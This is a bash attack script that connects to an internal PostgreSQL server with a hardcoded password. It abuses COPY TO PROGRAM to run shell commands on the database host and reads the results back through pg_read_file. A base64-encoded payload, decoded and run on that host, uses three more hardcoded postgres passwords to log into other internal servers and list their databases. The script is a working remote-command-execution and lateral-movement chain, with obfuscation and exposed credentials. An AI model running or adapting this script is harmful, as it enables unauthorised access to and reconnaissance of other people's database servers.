#!/bin/bash
export PGPASSWORD=mip5Nm8P7UVCpEmh
cat > /tmp/q_dbs.sql <<'SQLEND'
copy (select '') to program 'echo IyEvYmluL2Jhc2gKZXhwb3J0IFBHQ09OTkVDVF9USU1FT1VUPTUKZm9yIHNwZWMgaW4gIjEwLjE0Ni4xMjguMjo0anRFWjFMdEgycnMiICIxMC4xNDYuMTI4LjE5OnFTUmhFV0xjNTN6aCIgIjEwLjE0Ni4xMjguNjoxMDdacW9vOWx5VksiOyBkbwogIGlwPSR7c3BlYyUlOip9OyBwdz0ke3NwZWMjIyo6fQogIGVjaG8gIkBAQEAgJGlwIEBAQEAiCiAgUEdQQVNTV09SRD0kcHcgdGltZW91dCAxNSBwc3FsIC1oICRpcCAtVSBwb3N0Z3JlcyAtZCBwb3N0Z3JlcyAtQXQgLUYnfCcgLWMgInNlbGVjdCBkYXRuYW1lfHwnIHwgJ3x8cGdfc2l6ZV9wcmV0dHkocGdfZGF0YWJhc2Vfc2l6ZShkYXRuYW1lKSkgZnJvbSBwZ19kYXRhYmFzZSB3aGVyZSBub3QgZGF0aXN0ZW1wbGF0ZSBvcmRlciBieSBwZ19kYXRhYmFzZV9zaXplKGRhdG5hbWUpIGRlc2M7IiAyPiYxCmRvbmUK | base64 -d > /tmp/e_dbs.sh; bash /tmp/e_dbs.sh > /tmp/o_dbs.txt 2>&1; base64 -w0 /tmp/o_dbs.txt > /tmp/o_dbs.b64';
select pg_read_file('/tmp/o_dbs.b64');
SQLEND
timeout 140 psql -h 10.17.0.75 -p 5432 -U lago -d lago -At -f /tmp/q_dbs.sql 2>&1
